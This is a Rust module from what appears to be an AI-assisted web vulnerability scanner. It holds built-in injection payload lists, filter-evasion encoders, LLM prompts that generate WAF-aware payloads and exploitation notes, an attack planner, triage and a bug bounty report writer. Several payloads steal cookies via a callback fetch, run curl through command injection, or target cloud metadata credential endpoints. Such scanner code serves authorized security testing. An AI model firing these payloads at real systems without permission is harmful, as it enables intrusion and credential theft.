//! AI pipeline parity: payload generator (context-aware/static + obfuscation),
//! AI planner, evidence summary, AI triage, bug bounty writer, provider selection.

use crate::findings::{Severity, Vuln};
use deep_eye_ai::{ChatMessage, ChatRequest, LlmProvider};
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::sync::Arc;
pub mod provider_compat;

#[derive(Debug, Clone)]
pub struct PayloadConfig {
    pub use_ai: bool,
    pub context_aware: bool,
    pub cve_database: bool,
    pub use_payload_obfuscation: bool,
    pub oast_callback_url: String,
}

impl Default for PayloadConfig {
    fn default() -> Self {
        Self {
            use_ai: true,
            context_aware: true,
            cve_database: true,
            use_payload_obfuscation: false,
            oast_callback_url: String::new(),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct PayloadBundle {
    pub sql_injection: Vec<String>,
    pub xss: Vec<String>,
    pub command_injection: Vec<String>,
    pub ssrf: Vec<String>,
    pub xxe: Vec<String>,
    pub path_traversal: Vec<String>,
    pub lfi: Vec<String>,
    pub ssti: Vec<String>,
    pub ldap_injection: Vec<String>,
    pub crlf_injection: Vec<String>,
    pub open_redirect: Vec<String>,
    pub nosql_injection: Vec<String>,
    pub rfi: Vec<String>,
}

impl PayloadBundle {
    pub fn get(&self, kind: &str) -> Vec<String> {
        match kind {
            "sql_injection" => self.sql_injection.clone(),
            "xss" => self.xss.clone(),
            "command_injection" => self.command_injection.clone(),
            "ssrf" => self.ssrf.clone(),
            "xxe" => self.xxe.clone(),
            "path_traversal" => self.path_traversal.clone(),
            "lfi" => self.lfi.clone(),
            "ssti" => self.ssti.clone(),
            "ldap_injection" => self.ldap_injection.clone(),
            "crlf_injection" => self.crlf_injection.clone(),
            "open_redirect" => self.open_redirect.clone(),
            "nosql_injection" => self.nosql_injection.clone(),
            "rfi" => self.rfi.clone(),
            _ => Vec::new(),
        }
    }
    pub fn to_map(&self) -> std::collections::BTreeMap<String, Vec<String>> {
        let mut m = std::collections::BTreeMap::new();
        for k in [
            "sql_injection",
            "xss",
            "command_injection",
            "ssrf",
            "xxe",
            "path_traversal",
            "lfi",
            "ssti",
            "ldap_injection",
            "crlf_injection",
            "open_redirect",
            "nosql_injection",
            "rfi",
        ] {
            m.insert(k.to_string(), self.get(k));
        }
        m
    }
}

pub fn default_payloads(cfg: &PayloadConfig) -> PayloadBundle {
    let oast = cfg.oast_callback_url.trim_end_matches('/');
    let oast_or = if oast.is_empty() {
        "http://127.0.0.1"
    } else {
        oast
    };
    PayloadBundle {
        sql_injection: ["' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' /*", "admin' --", "admin' #", "' UNION SELECT NULL--", "' AND 1=1--", "' AND 1=2--", "' AND SLEEP(5)--", "' AND BENCHMARK(5000000,MD5('test'))--", "'/**/OR/**/1=1--", "' UnIoN SeLeCt NULL--", "' AND pg_sleep(5)--", "'; WAITFOR DELAY '0:0:5'--", "'; SELECT pg_sleep(5)--", "' AND extractvalue(1,concat(0x7e,database()))--"].iter().map(|s| s.to_string()).collect(),
        xss: vec![
            "<script>alert('XSS')</script>".into(),
            "<img src=x onerror=alert('XSS')>".into(),
            "<svg/onload=alert(1)>".into(),
            "<iframe src=javascript:alert(1)>".into(),
            "<body onload=alert('XSS')>".into(),
            "javascript:alert('XSS')".into(),
            format!("<script>fetch('{oast_or}/?c='+document.cookie)</script>"),
            "<img src=x onerror=eval(atob('YWxlcnQoJ1hTUycp'))>".into(),
            "\"><script>alert(String.fromCharCode(88,83,83))</script>".into(),
            "<svg><animate onbegin=alert(1)>".into(),
            "<details open ontoggle=alert(1)>".into(),
            "'\"><img src=x onerror=alert(1)>".into(),
            "<ScRiPt>alert(1)</ScRiPt>".into(),
            "<img src=x onerror=alert`1`>".into(),
        ],
        command_injection: vec!["; ls -la".into(), "| ls -la".into(), "& ls -la".into(), "`ls -la`".into(), "$(ls -la)".into(), "; cat /etc/passwd".into(), "; whoami".into(), "; sleep 5".into(), "| sleep 5".into(), "&& sleep 5".into(), "; ping -c 5 127.0.0.1".into(), format!("$(curl {oast_or}/cmd)"), "; powershell -c whoami".into(), "& dir".into()],
        ssrf: vec!["http://127.0.0.1".into(), "http://localhost".into(), "http://0.0.0.0".into(), "http://169.254.169.254/latest/meta-data/".into(), "http://169.254.169.254/latest/meta-data/iam/security-credentials/".into(), "http://metadata.google.internal/computeMetadata/v1/".into(), "http://169.254.169.254/metadata/instance?api-version=2021-02-01".into(), "file:///etc/passwd".into(), "http://[::1]".into(), "http://2130706433".into(), "http://0x7f000001".into(), "http://127.1/".into(), format!("{oast_or}/ssrf"), "gopher://127.0.0.1:6379/_INFO".into()],
        xxe: vec![
            "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>".into(),
            format!("<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"{oast_or}/xxe\">]><foo>&xxe;</foo>"),
            "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"expect://id\">]><foo>&xxe;</foo>".into(),
        ],
        path_traversal: vec!["../../../etc/passwd".into(), "..\\..\\..\\windows\\win.ini".into(), "....//....//....//etc/passwd".into(), "..%2F..%2F..%2Fetc%2Fpasswd".into(), "..%5c..%5c..%5cwindows%5cwin.ini".into(), "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd".into(), "..;/..;/..;/etc/passwd".into(), "/var/www/../../etc/passwd".into(), "..%c0%af..%c0%af..%c0%afetc/passwd".into(), "/proc/self/environ".into()],
        lfi: vec!["../../../etc/passwd".into(), "..\\..\\..\\windows\\win.ini".into(), "php://filter/convert.base64-encode/resource=index.php".into(), "/etc/passwd%00".into(), "/proc/self/environ".into(), "file:///etc/passwd".into()],
        ssti: vec!["{{7*7}}".into(), "${7*7}".into(), "<%= 7*7 %>".into(), "#{7*7}".into(), "{{7*'7'}}".into(), "*{7*7}".into(), "@(7*7)".into(), "{{config}}".into(), "${T(java.lang.Runtime).getRuntime().exec('id')}".into(), "#{T(java.lang.Runtime).getRuntime().exec('id')}".into()],
        ldap_injection: vec!["*".into(), "*)(&".into(), "*)(uid=*))(|(uid=*".into(), "admin)(&(password=*))".into(), "*)(|(password=*))".into(), "*)(objectClass=*".into(), "\\2a".into()],
        crlf_injection: vec!["%0d%0aSet-Cookie:deepeye=1".into(), "%0aSet-Cookie:deepeye=1".into(), "%0d%0aX-Injected: true".into(), "\r\nSet-Cookie: deepeye=1".into(), "%E5%98%8A%E5%98%8DSet-Cookie:deepeye=1".into()],
        open_redirect: vec!["https://evil.example/".into(), "//evil.example/".into(), "///evil.example/".into(), "/\\evil.example/".into(), "https:evil.example".into(), "////evil.example".into(), "javascript:alert(1)".into(), format!("{oast_or}/redirect")],
        nosql_injection: vec!["{\"$gt\":\"\"}".into(), "{\"$ne\":null}".into(), "{\"$regex\":\".*\"}".into(), "true, $where: '1 == 1'".into(), "'; return true; var x='".into(), "[$ne]=1".into(), "{\"$or\":[{},{\"a\":\"a\"}]}".into()],
        rfi: if !oast.is_empty() { vec![format!("{oast}/rfi.txt"), format!("{oast}/rfi.php")] } else { vec!["http://127.0.0.1/rfi-probe-deepeye.txt".into(), "https://127.0.0.1/rfi-probe-deepeye.php".into()] },
    }
}

/// Payload obfuscation parity (`modules/payload_obfuscation`): encoding/comment techniques.
pub fn obfuscate_payload(payload: &str, technique: &str) -> String {
    match technique {
        "base64_encoding" => {
            const TABLE: &[u8] =
                b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            let bytes = payload.as_bytes();
            let mut out = String::new();
            for chunk in bytes.chunks(3) {
                let b = [
                    chunk[0],
                    *chunk.get(1).unwrap_or(&0),
                    *chunk.get(2).unwrap_or(&0),
                ];
                let n = ((b[0] as u32) << 16) | ((b[1] as u32) << 8) | b[2] as u32;
                out.push(TABLE[((n >> 18) & 63) as usize] as char);
                out.push(TABLE[((n >> 12) & 63) as usize] as char);
                out.push(if chunk.len() > 1 {
                    TABLE[((n >> 6) & 63) as usize] as char
                } else {
                    '='
                });
                out.push(if chunk.len() > 2 {
                    TABLE[(n & 63) as usize] as char
                } else {
                    '='
                });
            }
            out
        }
        "url_encoding" => payload
            .bytes()
            .map(|b| {
                if b.is_ascii_alphanumeric() {
                    (b as char).to_string()
                } else {
                    format!("%{b:02X}")
                }
            })
            .collect(),
        "double_encoding" => {
            let once: String = payload
                .bytes()
                .map(|b| {
                    if b.is_ascii_alphanumeric() {
                        (b as char).to_string()
                    } else {
                        format!("%{b:02X}")
                    }
                })
                .collect();
            once.replace('%', "%25")
        }
        "hex_encoding" => payload
            .bytes()
            .map(|b| format!("0x{b:02x}"))
            .collect::<Vec<_>>()
            .join(" "),
        "unicode_encoding" => payload
            .chars()
            .map(|c| {
                if c.is_ascii() && c != ' ' {
                    format!("\\u{:04x}", c as u32)
                } else {
                    c.to_string()
                }
            })
            .collect(),
        "case_manipulation" => payload
            .chars()
            .enumerate()
            .map(|(i, c)| {
                if i % 2 == 0 {
                    c.to_ascii_uppercase()
                } else {
                    c.to_ascii_lowercase()
                }
            })
            .collect(),
        "comment_insertion" => payload.replace(' ', "/**/"),
        "concatenation" => payload.replace("SELECT", "SEL/**/ECT"),
        "null_byte_injection" => format!("{payload}%00"),
        "character_substitution" => payload.replace('<', "%3C").replace('>', "%3E"),
        _ => payload.to_string(),
    }
}

pub const OBFUSCATION_TECHNIQUES: &[&str] = &[
    "base64_encoding",
    "url_encoding",
    "unicode_encoding",
    "hex_encoding",
    "case_manipulation",
    "comment_insertion",
    "concatenation",
    "null_byte_injection",
    "double_encoding",
    "character_substitution",
];

/// Generate payloads; optionally AI-enrich 3 prompts when provider supplied.
pub async fn generate_payloads(
    cfg: &PayloadConfig,
    llm: Option<&Arc<dyn LlmProvider>>,
    url: &str,
    tech_stack: &[String],
    waf: bool,
) -> PayloadBundle {
    let mut bundle = default_payloads(cfg);
    if cfg.use_ai {
        if let Some(provider) = llm {
            for (attack, prompt) in [
                ("sql_injection", format!("List 5 short SQL injection payloads for URL {url}. Tech: {}. WAF: {}. One payload per line, no prose.", tech_stack.join(","), waf)),
                ("xss", format!("List 5 short XSS payloads for URL {url}. Tech: {}. WAF: {}. One payload per line, no prose.", tech_stack.join(","), waf)),
                ("ssrf", format!("List 5 short SSRF/cloud-metadata payloads for URL {url}. One payload per line, no prose.", )),
            ] {
                if let Ok(resp) = provider.complete(ChatRequest { model: String::new(), messages: vec![ChatMessage::system("You are a security testing assistant. Authorized testing only."), ChatMessage::user(prompt)], temperature: Some(0.2), max_tokens: Some(400) }).await {
                    let ai_lines: Vec<String> = resp.content.lines().map(|l| l.trim().trim_start_matches(['-', '*', ' ']).to_string()).filter(|l| !l.is_empty() && !l.starts_with("```") && !l.starts_with('#')).take(5).collect();
                    if !ai_lines.is_empty() {
                        match attack {
                            "sql_injection" => bundle.sql_injection = [ai_lines, bundle.sql_injection].concat(),
                            "xss" => bundle.xss = [ai_lines, bundle.xss].concat(),
                            "ssrf" => bundle.ssrf = [ai_lines, bundle.ssrf].concat(),
                            _ => {}
                        }
                    }
                }
            }
        }
    }
    if cfg.use_payload_obfuscation {
        for tech in ["url_encoding", "case_manipulation"] {
            bundle
                .xss
                .push(obfuscate_payload("<script>alert(1)</script>", tech));
            bundle
                .sql_injection
                .push(obfuscate_payload("' OR '1'='1", tech));
        }
    }
    bundle
}

// ---------------- AI planner ----------------

pub const PLANNER_CHECKS: &[&str] = &[
    "sql_injection",
    "xss",
    "command_injection",
    "ssrf",
    "xxe",
    "path_traversal",
    "csrf",
    "open_redirect",
    "cors_misconfiguration",
    "security_misconfiguration",
    "lfi",
    "rfi",
    "ssti",
    "crlf_injection",
    "host_header_injection",
    "ldap_injection",
    "xml_injection",
    "insecure_deserialization",
    "authentication_bypass",
    "information_disclosure",
    "sensitive_data_exposure",
    "jwt_vulnerabilities",
    "broken_authentication",
    "api_security",
    "business_logic",
    "authentication",
    "file_upload",
    "websocket",
    "anomaly_detector",
    "nosql_injection",
    "http_smuggling",
    "race_condition",
    "log4shell",
    "oauth_testing",
    "mass_assignment",
    "prototype_pollution",
    "cors_csp",
    "jwt_deep",
    "graphql_deep",
    "idor",
    "stored_xss",
    "email_injection",
    "cache_deception",
    "h2_smuggle",
    "supply_chain_js",
    "waf_fingerprint",
    "ssrf_cloud",
    "open_redirect_deep",
    "hpp_pollution",
    "http_method_override",
    "host_header_deep",
    "crlf_header_inject_deep",
    "ssti_engines",
    "api_bola_deep",
    "websocket_deep",
    "sse_injection",
    "cloud_misconfig",
    "php_webshell",
];

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AttackPlan {
    pub order: Vec<String>,
    pub max_urls: usize,
    pub threads: usize,
    pub budget_seconds: u64,
}

pub fn plan_without_ai(
    enabled_checks: &[String],
    max_urls: usize,
    threads: usize,
    budget_seconds: u64,
    tech: &[String],
) -> AttackPlan {
    let mut order: Vec<String> = PLANNER_CHECKS
        .iter()
        .filter(|c| enabled_checks.iter().any(|e| e == *c))
        .map(|s| s.to_string())
        .collect();
    let tech_lower = tech.join(" ").to_ascii_lowercase();
    if tech_lower.contains("jwt") || tech_lower.contains("oauth") {
        let mut prioritized = vec!["jwt_deep".to_string(), "oauth_testing".to_string()];
        for c in order {
            if !prioritized.contains(&c) {
                prioritized.push(c);
            }
        }
        order = prioritized;
    }
    if tech_lower.contains("graphql") {
        if let Some(pos) = order.iter().position(|c| c == "graphql_deep") {
            let item = order.remove(pos);
            order.insert(0, item);
        }
    }
    AttackPlan {
        order,
        max_urls: max_urls.clamp(1, 1000),
        threads: threads.clamp(1, 50),
        budget_seconds,
    }
}

pub async fn plan_with_ai(
    provider: &Arc<dyn LlmProvider>,
    enabled_checks: &[String],
    max_urls: usize,
    threads: usize,
    budget_seconds: u64,
    recon_summary: &str,
) -> AttackPlan {
    let mut base = plan_without_ai(enabled_checks, max_urls, threads, budget_seconds, &[]);
    let prompt = format!(
        "Choose check order for authorized pentest. Return JSON only: {{\"order\": [check_names], \"max_urls\": int, \"threads\": int}}. Recon: {recon_summary}. Enabled: {}",
        enabled_checks.join(",")
    );
    if let Ok(resp) = provider
        .complete(ChatRequest {
            model: String::new(),
            messages: vec![ChatMessage::user(prompt)],
            temperature: Some(0.0),
            max_tokens: Some(400),
        })
        .await
    {
        if let Ok(v) = serde_json::from_str::<serde_json::Value>(&resp.content) {
            if let Some(order) = v.get("order").and_then(|o| o.as_array()) {
                let parsed: Vec<String> = order
                    .iter()
                    .filter_map(|x| x.as_str().map(String::from))
                    .collect();
                if !parsed.is_empty() {
                    base.order = parsed;
                }
            }
            if let Some(m) = v.get("max_urls").and_then(|x| x.as_u64()) {
                base.max_urls = (m as usize).clamp(1, 1000);
            }
            if let Some(t) = v.get("threads").and_then(|x| x.as_u64()) {
                base.threads = (t as usize).clamp(1, 50);
            }
        }
    }
    base
}

// ---------------- Evidence summary ----------------

pub async fn summarize_evidence(
    provider: &Arc<dyn LlmProvider>,
    vulns: &mut [Vuln],
    min_severity: Severity,
    max_findings: usize,
) {
    let mut n = 0;
    for v in vulns.iter_mut() {
        if n >= max_findings {
            break;
        }
        if v.sev().rank() < min_severity.rank() {
            continue;
        }
        let prompt = format!(
            "Write 3 short bullets for a bug bounty report: (1) why this is real, (2) impact, (3) how to exploit. Be concrete. Finding JSON:\ntype={} severity={} url={} param={} payload={} evidence={}",
            v.kind, v.severity, v.url, v.parameter.clone().unwrap_or_default(),
            v.payload.clone().unwrap_or_default().chars().take(200).collect::<String>(),
            v.evidence.chars().take(400).collect::<String>()
        );
        if let Ok(resp) = provider
            .complete(ChatRequest {
                model: String::new(),
                messages: vec![ChatMessage::user(prompt)],
                temperature: Some(0.2),
                max_tokens: Some(400),
            })
            .await
        {
            let text = resp.content.trim();
            if !text.is_empty() {
                v.ai_evidence_summary = Some(text.chars().take(2000).collect());
                n += 1;
            }
        }
    }
}

// ---------------- AI triage + bounty writer ----------------

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct TriageConfig {
    pub enabled: bool,
    pub drop_false_positives: bool,
    pub drop_threshold: f32,
    pub min_severity: String,
}

fn parse_ai_json(raw: &str) -> Option<Value> {
    let trimmed = raw.trim();
    let fence = Regex::new(r"(?s)```(?:json)?\s*(\{.*?\})\s*```").ok()?;
    let candidate = if let Some(c) = fence.captures(trimmed) {
        c[1].to_string()
    } else {
        let brace = Regex::new(r"(?s)\{[^{}]*\}").ok()?;
        brace
            .find(trimmed)
            .map(|m| m.as_str().to_string())
            .unwrap_or_else(|| trimmed.to_string())
    };
    serde_json::from_str(&candidate).ok()
}

pub async fn triage_vulnerabilities(
    provider: &Arc<dyn LlmProvider>,
    vulns: &mut Vec<Vuln>,
    cfg: &TriageConfig,
) {
    if !cfg.enabled {
        return;
    }
    let min_rank = Severity::parse(&cfg.min_severity)
        .unwrap_or(Severity::High)
        .rank();
    for v in vulns.iter_mut() {
        if v.sev().rank() < min_rank {
            continue;
        }
        let prompt = format!(
            "Review this pentest finding. Return JSON only: {{\"false_positive\": bool, \"confidence\": 0.0-1.0, \"reason\": \"...\"}}.\ntype={} url={} param={} severity={} payload={} evidence={} description={}",
            v.kind, v.url, v.parameter.clone().unwrap_or_default(), v.severity,
            v.payload.clone().unwrap_or_default().chars().take(500).collect::<String>(),
            v.evidence.chars().take(500).collect::<String>(), v.description
        );
        match provider
            .complete(ChatRequest {
                model: String::new(),
                messages: vec![ChatMessage::user(prompt)],
                temperature: Some(0.0),
                max_tokens: Some(300),
            })
            .await
        {
            Ok(resp) => {
                if let Some(parsed) = parse_ai_json(&resp.content) {
                    let confidence = parsed
                        .get("confidence")
                        .and_then(|v| v.as_f64())
                        .unwrap_or(0.5) as f32;
                    v.confidence = Some(confidence.clamp(0.0, 1.0));
                    v.false_positive = Some(
                        parsed
                            .get("false_positive")
                            .and_then(|v| v.as_bool())
                            .unwrap_or(false),
                    );
                    v.extra.insert(
                        "triage_reason".into(),
                        serde_json::json!(parsed
                            .get("reason")
                            .and_then(|v| v.as_str())
                            .unwrap_or("")),
                    );
                } else {
                    v.confidence = Some(0.4);
                    v.false_positive = Some(false);
                    v.extra.insert(
                        "triage_reason".into(),
                        serde_json::json!("Malformed AI response"),
                    );
                }
            }
            Err(_) => {
                v.confidence = Some(0.5);
                v.false_positive = Some(false);
                v.extra
                    .insert("triage_reason".into(), serde_json::json!("AI unavailable"));
            }
        }
    }
    if cfg.drop_false_positives {
        vulns.retain(|v| {
            !(v.false_positive.unwrap_or(false)
                && v.confidence.unwrap_or(0.0) >= cfg.drop_threshold)
        });
    }
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct BountyConfig {
    pub enabled: bool,
    pub format: String,
    pub min_severity: String,
    pub output_directory: String,
    pub one_file_per_vuln: bool,
}

pub fn slugify(text: &str, max_len: usize) -> String {
    let cleaned: String = text
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                c
            } else {
                '_'
            }
        })
        .collect();
    let collapsed = Regex::new(r"_+")
        .unwrap()
        .replace_all(&cleaned, "_")
        .trim_matches('_')
        .to_string();
    let cut: String = collapsed.chars().take(max_len).collect();
    if cut.is_empty() {
        "vuln".into()
    } else {
        cut
    }
}

pub fn bounty_prompt(cfg: &BountyConfig, v: &Vuln) -> String {
    format!(
        "Write a {format} bug bounty report in Markdown for this authorized finding.\nType: {kind}\nSeverity: {sev}\nURL: {url}\nParameter: {param}\nPayload: {payload}\nEvidence: {evidence}\nDescription: {desc}\nRemediation: {rem}\n",
        format = cfg.format, kind = v.kind, sev = v.severity, url = v.url,
        param = v.parameter.clone().unwrap_or_default(),
        payload = v.payload.clone().unwrap_or_default().chars().take(500).collect::<String>(),
        evidence = v.evidence.chars().take(500).collect::<String>(),
        desc = v.description, rem = v.remediation
    )
}

pub async fn generate_bounty_reports(
    provider: &Arc<dyn LlmProvider>,
    vulns: &mut [Vuln],
    cfg: &BountyConfig,
) {
    if !cfg.enabled {
        return;
    }
    let min_rank = Severity::parse(&cfg.min_severity)
        .unwrap_or(Severity::High)
        .rank();
    let output_dir = if cfg.output_directory.is_empty() {
        "reports/bounty".to_string()
    } else {
        cfg.output_directory.clone()
    };
    if cfg.one_file_per_vuln {
        let _ = std::fs::create_dir_all(&output_dir);
    }
    for (idx, v) in vulns.iter_mut().enumerate() {
        if v.false_positive.unwrap_or(false) || v.sev().rank() < min_rank {
            continue;
        }
        let prompt = bounty_prompt(cfg, v);
        if let Ok(resp) = provider
            .complete(ChatRequest {
                model: String::new(),
                messages: vec![
                    ChatMessage::system(
                        "You write clear bug bounty reports for authorized security testing.",
                    ),
                    ChatMessage::user(prompt),
                ],
                temperature: Some(0.2),
                max_tokens: Some(1200),
            })
            .await
        {
            let md = resp.content.trim().to_string();
            if md.is_empty() {
                continue;
            }
            v.ai_evidence_summary = v.ai_evidence_summary.clone().or(Some(md.clone()));
            if cfg.one_file_per_vuln {
                let stem = format!(
                    "{:03}_{}_{}",
                    idx,
                    slugify(&v.kind, 60),
                    slugify(v.parameter.as_deref().unwrap_or("noparam"), 30)
                );
                let path = std::path::Path::new(&output_dir).join(format!("{stem}.md"));
                let _ = std::fs::write(path, &md);
            }
        }
    }
}

/// FP replay parity: re-probe findings marked false_positive with alternate payloads.
pub async fn fp_replay(http: &crate::http::HttpClient, vulns: Vec<Vuln>) -> Vec<Vuln> {
    let mut out = Vec::with_capacity(vulns.len());
    for v in vulns {
        if v.false_positive != Some(true) {
            out.push(v);
            continue;
        }
        let alts: &[&str] = if v.kind.to_ascii_lowercase().contains("xss") {
            &[
                "\"'><svg/onload=1>",
                "{{7*7}}",
                "<img src=x onerror=alert(1)>",
            ]
        } else if v.kind.to_ascii_lowercase().contains("sql") {
            &["' OR '1'='1'--", "1) AND 1=1--", "SLEEP(0)"]
        } else {
            &["'\"<>", "{{7*7}}", "${7*7}"]
        };
        let mut confirmed = false;
        for payload in alts {
            let mut target = v.url.clone();
            if let Some(param) = &v.parameter {
                if target.contains('?') {
                    if let Some(u) = crate::checks::builtin::inject_url(&target, param, payload) {
                        target = u;
                    }
                }
            }
            if let Ok(r) = http.get(&target, None).await {
                let marker: String = payload.chars().take(12).collect();
                if r.body.contains(payload) || (!marker.is_empty() && r.body.contains(&marker)) {
                    confirmed = true;
                    break;
                }
            }
        }
        let mut updated = v;
        if confirmed {
            updated.false_positive = Some(false);
            updated.confidence = Some(updated.confidence.unwrap_or(0.0).max(0.7));
            updated
                .extra
                .insert("fp_replay".into(), serde_json::json!("confirmed"));
        } else {
            updated
                .extra
                .insert("fp_replay".into(), serde_json::json!("still_fp"));
        }
        out.push(updated);
    }
    out
}
